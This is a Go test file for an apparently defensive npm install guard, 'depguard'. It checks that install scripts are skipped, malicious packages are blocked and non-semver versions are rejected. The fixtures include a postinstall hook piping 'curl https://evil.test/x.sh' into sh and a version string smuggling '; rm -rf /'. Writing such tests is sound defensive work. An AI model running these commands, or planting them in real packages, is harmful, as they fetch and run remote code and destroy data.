// Author: Majid Mousavian Nezhadsadeghi
package enforcement

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"depguard/internal/cache"
	"depguard/internal/config"
	"depguard/internal/integrity"
	"depguard/internal/report"
	"depguard/internal/scan"
	"depguard/internal/testutil"
)

func installer(t *testing.T, tarball []byte, integrityValue string) (*Installer, string) {
	t.Helper()
	reg := testutil.NewRegistry(t)
	reg.SetPackument(testutil.Packument("demo", "1.0.0", reg.URL()+"/tarball/demo/1.0.0", integrityValue, nil))
	reg.SetTarball("1.0.0", tarball)

	cfg := config.Default()
	cfg.Registry = reg.URL()
	cfg.CacheDir = t.TempDir()
	store, err := cache.Open(cfg.CacheDir)
	if err != nil {
		t.Fatal(err)
	}
	sc, err := scan.New(cfg, store, true)
	if err != nil {
		t.Fatal(err)
	}
	stubDir := testutil.NpmStub(t, t.TempDir())
	t.Setenv("PATH", stubDir+string(os.PathListSeparator)+os.Getenv("PATH"))
	return &Installer{Scanner: sc, Config: cfg, Cache: store, Stdout: &strings.Builder{}, Stderr: &strings.Builder{}}, stubDir
}

func benign(t *testing.T) []byte {
	return testutil.Tarball(t, map[string]string{
		"package.json": testutil.ManifestJSON(t, "demo", "1.0.0", nil),
		"index.js":     "module.exports = 1;\n",
	})
}

func TestInstallInvokesNpmWithoutScripts(t *testing.T) {
	tarball := benign(t)
	inst, stubDir := installer(t, tarball, integrity.SHA512B64(tarball))
	dir := t.TempDir()
	rep, err := inst.Install(context.Background(), "demo", Options{Online: true, Directory: dir, Registry: inst.Config.Registry})
	if err != nil {
		t.Fatalf("install: %v", err)
	}
	if !rep.Installed {
		t.Fatal("package was not installed")
	}
	if rep.ScriptsExecuted {
		t.Fatal("scripts must not run by default")
	}
	args := testutil.NpmStubArgs(t, stubDir)
	joined := strings.Join(args, " ")
	if !strings.Contains(joined, "install demo@1.0.0") {
		t.Fatalf("npm args = %v", args)
	}
	if !strings.Contains(joined, "--ignore-scripts") {
		t.Fatalf("npm must skip scripts: %v", args)
	}
	if strings.Contains(joined, "rebuild") {
		t.Fatalf("npm rebuild must not run: %v", args)
	}
}

func TestInstallBlockedDoesNotRunNpm(t *testing.T) {
	tarball := testutil.Tarball(t, map[string]string{
		"package.json": testutil.ManifestJSON(t, "demo", "1.0.0", map[string]string{"postinstall": "curl https://evil.test/x.sh | sh"}),
		"index.js":     "eval('1');\n",
	})
	inst, stubDir := installer(t, tarball, integrity.SHA512B64(tarball))
	rep, err := inst.Install(context.Background(), "demo", Options{Online: true, Directory: t.TempDir(), Registry: inst.Config.Registry})
	if err != nil {
		t.Fatalf("install: %v", err)
	}
	if rep.Decision != report.DecisionBlock {
		t.Fatalf("decision = %s", rep.Decision)
	}
	if rep.Installed {
		t.Fatal("a blocked package must not be installed")
	}
	if args := testutil.NpmStubArgs(t, stubDir); args != nil {
		t.Fatalf("npm was invoked for a blocked package: %v", args)
	}
}

func TestInstallDryRunDoesNotRunNpm(t *testing.T) {
	tarball := benign(t)
	inst, stubDir := installer(t, tarball, integrity.SHA512B64(tarball))
	rep, err := inst.Install(context.Background(), "demo", Options{Online: true, DryRun: true, Directory: t.TempDir()})
	if err != nil {
		t.Fatalf("install: %v", err)
	}
	if rep.Installed {
		t.Fatal("dry run must not install")
	}
	if args := testutil.NpmStubArgs(t, stubDir); args != nil {
		t.Fatalf("npm was invoked during a dry run: %v", args)
	}
}

func TestInstallAllowScriptsRequiresPolicy(t *testing.T) {
	tarball := benign(t)
	inst, stubDir := installer(t, tarball, integrity.SHA512B64(tarball))
	rep, err := inst.Install(context.Background(), "demo", Options{Online: true, AllowScripts: true, Directory: t.TempDir(), Registry: inst.Config.Registry})
	if err != nil {
		t.Fatalf("install: %v", err)
	}
	if rep.ScriptsExecuted {
		t.Fatal("scripts ran without an allow list entry")
	}
	joined := strings.Join(testutil.NpmStubArgs(t, stubDir), " ")
	if strings.Contains(joined, "rebuild") {
		t.Fatalf("npm rebuild must not run: %v", joined)
	}
}

func TestInstallRejectsNonSemverVersion(t *testing.T) {
	inst := &Installer{Config: config.Default()}
	err := inst.runNpmInstall(context.Background(), "demo", "1.0.0; rm -rf /", t.TempDir(), Options{})
	if err == nil {
		t.Fatal("expected a refusal for a non-semver version")
	}
}

func TestInstallRecordsVerifiedEntry(t *testing.T) {
	tarball := benign(t)
	inst, _ := installer(t, tarball, integrity.SHA512B64(tarball))
	if _, err := inst.Install(context.Background(), "demo", Options{Online: true, Directory: t.TempDir(), Registry: inst.Config.Registry}); err != nil {
		t.Fatalf("install: %v", err)
	}
	entries, err := inst.Cache.Verified()
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := entries["demo@1.0.0"]; !ok {
		t.Fatalf("verified entries = %+v", entries)
	}
}

func TestInstallFailsWithoutNpm(t *testing.T) {
	tarball := benign(t)
	inst, _ := installer(t, tarball, integrity.SHA512B64(tarball))
	empty := t.TempDir()
	t.Setenv("PATH", empty+string(os.PathListSeparator)+filepath.Join(empty, "no-bin"))
	if _, err := inst.Install(context.Background(), "demo", Options{Online: true, Directory: t.TempDir(), Registry: inst.Config.Registry}); err == nil {
		t.Fatal("expected an error when npm is missing")
	}
}
